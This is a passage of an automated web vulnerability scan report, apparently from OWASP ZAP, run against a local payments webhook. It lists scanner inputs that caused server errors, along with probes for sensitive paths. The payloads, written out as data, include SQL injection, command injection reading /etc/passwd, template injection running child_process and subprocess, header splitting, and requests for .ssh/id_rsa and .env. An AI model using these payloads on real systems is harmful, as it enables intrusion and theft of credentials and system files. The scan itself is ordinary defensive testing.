* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe;start-sleep -s 15.0")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\" / (DBMS_SESSION.SLEEP(15)) / \"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\" / \"java.lang.Thread.sleep\"(15000) / \"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\" / sleep(15) / \"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\" WAITFOR DELAY '0:0:15' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\" and 0 in (select sleep(15) ) -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\" where 0 in (select sleep(15) ) -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\"&sleep 15.0&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\"&timeout /T 15.0&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\";sleep 15.0;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\";start-sleep -s 15.0")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\"|timeout /T 15.0")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe|timeout /T 15.0")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("Set-cookie: Tamper=7563df3f-6b47-45f7-b804-6bd6c8ae27ca")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("URL='http://7415815586491904647.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("WEB-INF/web.xml")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("WEB-INF\\web.xml")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\"+response.write(152,682*183,006)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\"; select \"java.lang.Thread.sleep\"(15000) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\"case when cast(pg_sleep(15.0) as varchar) > '' then 0 else 1 end -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\"java.lang.Thread.sleep\"(15000)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\\WEB-INF\\web.xml")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("\\webhook")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("any?\nSet-cookie: Tamper=7563df3f-6b47-45f7-b804-6bd6c8ae27ca")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("any?\r\nSet-cookie: Tamper=7563df3f-6b47-45f7-b804-6bd6c8ae27ca")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("any?\r\nSet-cookie: Tamper=7563df3f-6b47-45f7-b804-6bd6c8ae27ca\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("any\nSet-cookie: Tamper=7563df3f-6b47-45f7-b804-6bd6c8ae27ca")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("any\r\nSet-cookie: Tamper=7563df3f-6b47-45f7-b804-6bd6c8ae27ca")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("any\r\nSet-cookie: Tamper=7563df3f-6b47-45f7-b804-6bd6c8ae27ca\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("c:/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("c:/Windows/system.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("c:\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("c:\\Windows\\system.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("case when cast(pg_sleep(15.0) as varchar) > '' then 0 else 1 end -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("case when cast(pg_sleep(15.0) as varchar) > '' then 0 else 1 end")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("http://\\7415815586491904647.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("https://7415815586491904647%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("https://7415815586491904647.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("https://7415815586491904647.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("https://\\7415815586491904647.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("response.write(152,682*183,006)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("thishouldnotexistandhopefullyitwillnot")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("webhook")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zApPX4sS")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj 1182*6522 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj#set($x=7155*6126)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj#{3969*9872}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj${1885*7343}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj<%=6660*9476%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj<p th:text=\"${8100*9586}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj{#7769*5354}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj{1224*7012}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj{@2331*3072}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj{@math key=\"2080\" method=\"multiply\" operand=\"9220\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj{{31390|add:34150}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj{{7397*6314}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj{{=8514*6655}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("zj{{print \"3320\" \"2431\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``
* URL: http://host.docker.internal:3000/payments/webhook/
  * Node Name: `http://host.docker.internal:3000/payments/webhook/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``


Instances: 199

### Solution



### Reference



#### CWE Id: [ 388 ](https://cwe.mitre.org/data/definitions/388.html)


#### WASC Id: 20

#### Source ID: 4

### [ Application Error Disclosure ](https://www.zaproxy.org/docs/alerts/90022/)



##### Low (Medium)

### Description

This page contains an error/warning message that may disclose sensitive information like the location of the file that produced the unhandled exception. This information can be used to launch further attacks against the web application. The alert could be a false positive if the error message is found inside a documentation page.

* URL: http://host.docker.internal:3000/payments/webhook
  * Node Name: `http://host.docker.internal:3000/payments/webhook ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `HTTP/1.1 500 Internal Server Error`
  * Other Info: ``


Instances: 1

### Solution

Review the source code of this page. Implement custom error pages. Consider implementing a mechanism to provide a unique error reference/identifier to the client (browser) while logging the details on the server side and not exposing them to the user.

### Reference



#### CWE Id: [ 550 ](https://cwe.mitre.org/data/definitions/550.html)


#### WASC Id: 13

#### Source ID: 3

### [ A Client Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Informational (High)

### Description

A response code of 404 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://host.docker.internal:3000
  * Node Name: `http://host.docker.internal:3000`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000%3Faaa=bbb
  * Node Name: `http://host.docker.internal:3000 (aaa)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://host.docker.internal:3000%3Fclass.module.classLoader.DefaultAssertionStatus=nonsense
  * Node Name: `http://host.docker.internal:3000 (class.module.classLoader.DefaultAssertio...)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://host.docker.internal:3000/
  * Node Name: `http://host.docker.internal:3000/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/%3Fname=abc
  * Node Name: `http://host.docker.internal:3000/ (name)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.DS_Store
  * Node Name: `http://host.docker.internal:3000/.DS_Store`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/._darcs
  * Node Name: `http://host.docker.internal:3000/._darcs`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.bzr
  * Node Name: `http://host.docker.internal:3000/.bzr`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.env
  * Node Name: `http://host.docker.internal:3000/.env`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.git/config
  * Node Name: `http://host.docker.internal:3000/.git/config`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.hg
  * Node Name: `http://host.docker.internal:3000/.hg`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.htaccess
  * Node Name: `http://host.docker.internal:3000/.htaccess`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.idea/WebServers.xml
  * Node Name: `http://host.docker.internal:3000/.idea/WebServers.xml`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.php_cs.cache
  * Node Name: `http://host.docker.internal:3000/.php_cs.cache`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.ssh/id_dsa
  * Node Name: `http://host.docker.internal:3000/.ssh/id_dsa`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.ssh/id_rsa
  * Node Name: `http://host.docker.internal:3000/.ssh/id_rsa`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.svn/entries
  * Node Name: `http://host.docker.internal:3000/.svn/entries`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.svn/wc.db
  * Node Name: `http://host.docker.internal:3000/.svn/wc.db`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/.zap6792090659384418170
  * Node Name: `http://host.docker.internal:3000/.zap6792090659384418170`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/3515724307419432365
  * Node Name: `http://host.docker.internal:3000/3515724307419432365`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/BitKeeper
  * Node Name: `http://host.docker.internal:3000/BitKeeper`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/CHANGELOG.txt
  * Node Name: `http://host.docker.internal:3000/CHANGELOG.txt`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/CVS/root
  * Node Name: `http://host.docker.internal:3000/CVS/root`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3000/DEADJOE
  * Node Name: `http://host.docker.internal:3000/DEADJOE`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
